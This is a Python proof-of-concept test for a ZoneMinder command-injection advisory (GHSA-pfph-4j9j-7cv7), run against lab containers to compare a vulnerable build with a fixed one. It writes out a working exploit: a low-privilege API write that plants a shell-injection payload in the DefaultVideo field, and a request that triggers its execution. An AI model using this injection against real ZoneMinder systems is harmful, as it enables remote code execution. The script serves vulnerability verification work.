#!/usr/bin/env python3
"""GHSA-pfph-4j9j-7cv7 -- RCE from an account whose only permission is
`Events=Edit`. No CVE was assigned; the GHSA identifier is the only one that
exists, so it is what the file is named after.

Two halves, and the first is required for the second to mean anything:

  write    PUT /zm/api/events/<id>.json   Event[DefaultVideo]=...
           In 1.38.1 `EventsController::edit()` gates on
           `$user->Events() == 'Edit'` and the per-monitor view ACL, never on
           `System`, and does not field-filter `DefaultVideo`.

  trigger  GET /zm/index.php?view=request&request=event&action=video
           needs only `canView('Events')`; it shells out to zmvideo.pl, which
           re-reads the row and rebuilds its own command at
           `ZoneMinder/Event.pm:333`:

               $Config{ZM_PATH_FFMPEG} . ' -i '
               . ( $$self{DefaultVideo} ? $$self{DefaultVideo} : '%0Nd-capture.jpg' )
               ...
               my $output = qx($command);

           `DefaultVideo` is interpolated with no quoting at all, so a bare `;`
           is enough -- there is no quote to break out of. And because it is
           `qx()`, the injected command runs before ffmpeg is even started, so it
           does not matter that ffmpeg then fails for want of input frames.

1.38.5 fixes this in three independent places, and this PoC is written so that
each one is separately observable:

  1. `web/api/app/Model/Event.php` gains a validation rule:
         'rule' => array('custom', '/^(?!\\.\\.?$)[^\\/\\\\\\x00]+$/D')
     so a value containing `/` is rejected at write time. (A value *without* `/`
     still saves -- the rule is about path separators, not about `;`.)
  2. `EventsController::edit()` now also enforces the per-monitor ACL:
         if ( !$EventObj->canEdit() ) throw new UnauthorizedException(...)
  3. `Event.pm` builds the ffmpeg call as a **list** and forks/execs it with no
     shell, and `DefaultVideo()` runs through `basename()`. There is no shell to
     escape from, whatever the field holds.

Constraints that are NOT in the advisory, all found while building this:

  * `events.DefaultVideo` is `varchar(64)`, so the payload plus its redirection
    has to fit in 64 bytes.
  * `zmvideo.pl` rejects `rate < 0.25`, and the web UI divides the `rate`
    parameter by 100 -- so `rate=100` is what arrives as 1.00.
  * the event needs >= 2 `Frames` rows with different `Delta`; `zmvideo.pl`
    derives `FullLength` as `max(Delta)-min(Delta)` and divides by it.
  * the lab seeds `lowpriv`/`lowpriv` with `Events=Edit` and `System=None`. On
    1.38.5 that account is refused `configs/viewByName` (401) for reasons that
    have nothing to do with this advisory, so the PoC probes
    `host/getVersion` instead -- a reachability check, not a privilege one.

Three rows, one run:

  control   admin PUT a plain filename   saves on BOTH (the endpoint works)
  write     lowpriv PUT a path payload   saved on 1.38.1, refused on 1.38.5
  trigger   GET action=video             marker file written on 1.38.1 only

Exit 0 only when every row matches --expect.
"""

from __future__ import annotations

import argparse
import subprocess
import sys
import time

import labkit

CVE = "GHSA-pfph-4j9j-7cv7"
LOWPRIV = ("lowpriv", "lowpriv")
OUTDIR = "/var/cache/zoneminder/cache"
EVENT = "1"


def build_payload(outfile):
    """`;cmd>outfile;#` -- must fit varchar(64)."""
    payload = f"a.mp4;id>{outfile};#x"
    if len(payload) > 64:
        raise SystemExit(f"payload is {len(payload)} bytes, over varchar(64); "
                         f"pass a shorter --outfile")
    return payload


def read_in_container(container, path):
    """Read the marker file back. `docker exec` is the only way to see a file
    inside the container without publishing another port."""
    if not container:
        return None, "no --container given, cannot read the file back"
    out = subprocess.run(["docker", "exec", container, "cat", path],
                         capture_output=True, text=True, timeout=60)
    if out.returncode == 0:
        return out.stdout.strip(), None
    return None, (out.stderr or "").strip()[:200]


def main():
    ap = argparse.ArgumentParser()
    labkit.common_args(ap, CVE)
    ap.add_argument("--event", default=EVENT, help="event id to poison (default 1)")
    ap.add_argument("--outfile", default=f"{OUTDIR}/rce_pfph",
                    help="file the injected command writes, inside the container")
    args = ap.parse_args()

    try:
        run, container = labkit.boot(args, CVE)
    except labkit.LabError as exc:
        print(f"ERROR: {exc}", file=sys.stderr)
        return 1

    print(f"  {'request':<44}{'observed':<26}{'expected':<26}verdict")
    print("  " + "-" * 100)

    tok = labkit.token()
    outfile = args.outfile
    # `--target` points at an already-running lab, so boot() has no container id;
    # reading the marker file back needs one, hence --container. Without it the
    # trigger row cannot be judged at all, so say so instead of reporting "not
    # created" -- which would look like the vulnerability being absent.
    box = container or args.container
    if not box:
        print(f"ERROR: {CVE} proves execution by reading a file out of the "
              f"container, so a container is required. With --target, pass "
              f"--container <name> as well.", file=sys.stderr)
        labkit.cleanup(run, container, args, 1)
        return 1

    # ---------------------------------------------------------------- control
    # A plain filename must save on both builds. If it does not, the endpoint is
    # broken for unrelated reasons and the write row below would prove nothing.
    ok_admin, admin_op, detail = labkit.login(run.base)
    if not ok_admin:
        print(f"ERROR: could not authenticate as admin: {detail}", file=sys.stderr)
        labkit.cleanup(run, container, args, 1)
        return 1
    r = labkit.request(run.base, "PUT", f"/api/events/{args.event}.json",
                       data={"user": "admin", "pass": "admin",
                             "Event[DefaultVideo]": f"plain-{tok}.mp4"},
                       opener=admin_op)
    saved = r.status_code == 200 and "Saved" in r.text
    run.add("control   admin PUT a plain filename", saved,
            "saved" if saved else f"{r.status_code} {r.text.strip()[:40]}",
            "saved", status=r.status_code)

    # ---------------------------------------------------------------- write
    ok_low, low_op, detail = labkit.login(run.base, *LOWPRIV)
    reachable = labkit.request(run.base, "GET", "/api/host/getVersion.json",
                               params={"user": LOWPRIV[0], "pass": LOWPRIV[1]})
    if reachable.status_code != 200:
        print(f"ERROR: the {LOWPRIV[0]!r} account cannot reach the API at all "
              f"(HTTP {reachable.status_code}); the write row would not be about "
              f"this advisory.", file=sys.stderr)
        labkit.cleanup(run, container, args, 1)
        return 1

    payload = build_payload(outfile)
    print(f"  payload ({len(payload)}B): {payload}")
    r = labkit.request(run.base, "PUT", f"/api/events/{args.event}.json",
                       data={"user": LOWPRIV[0], "pass": LOWPRIV[1],
                             "Event[DefaultVideo]": payload})

    # "Saved" is in the JSON body, not implied by the status code: 1.38.5 answers
    # HTTP 200 with {"message":"Error"} when the validation rule rejects the value.
    wrote = r.status_code == 200 and '"message":"Saved"' in r.text
    if args.expect == "1.38.1":
        expected, ok_write = "saved", wrote
    else:
        expected, ok_write = "refused", not wrote
    run.add("write     lowpriv PUT Event[DefaultVideo]", ok_write,
            "saved" if wrote else "refused", expected,
            status=r.status_code, body=r.text.strip()[:120])

    # ---------------------------------------------------------------- trigger
    # Log in over the web UI as the same low-priv account and ask for video
    # generation. That path only needs canView('Events').
    subprocess.run(["docker", "exec", box, "rm", "-f", outfile],
                   capture_output=True, text=True, timeout=60)
    ok_low, low_op, _ = labkit.login(run.base, *LOWPRIV)
    labkit.request(run.base, "GET", "/index.php",
                   params={"view": "request", "request": "event", "action": "video",
                           "id": args.event, "videoFormat": "mp4",
                           "rate": "100", "scale": "100"},
                   opener=low_op, timeout=120)
    time.sleep(4)
    content, why = read_in_container(box, outfile)
    executed = bool(content and "uid=" in content)

    if args.expect == "1.38.1":
        expected, ok_trig = "executed", executed
        seen = "executed" if executed else "not created"
    else:
        expected, ok_trig = "not executed", not executed
        seen = "not executed" if not executed else "EXECUTED"
    run.add("trigger   GET action=video (lowpriv)", ok_trig, seen, expected,
            outfile=outfile, content=(content or why or "")[:200])

    if args.expect == "1.38.1":
        headline = (f"a user with only Events=Edit wrote DefaultVideo through the "
                    f"API and zmvideo.pl executed it: {content.splitlines()[0] if content else '-'}")
    else:
        headline = ("the low-privileged write is refused and the trigger produces "
                    "no execution on the fixed build")
    headline_ok = ok_write and ok_trig if args.expect == "1.38.1" else ok_trig
    code = run.finish(headline_ok, headline, args.json)
    labkit.cleanup(run, container, args, code)
    return code


if __name__ == "__main__":
    sys.exit(main())
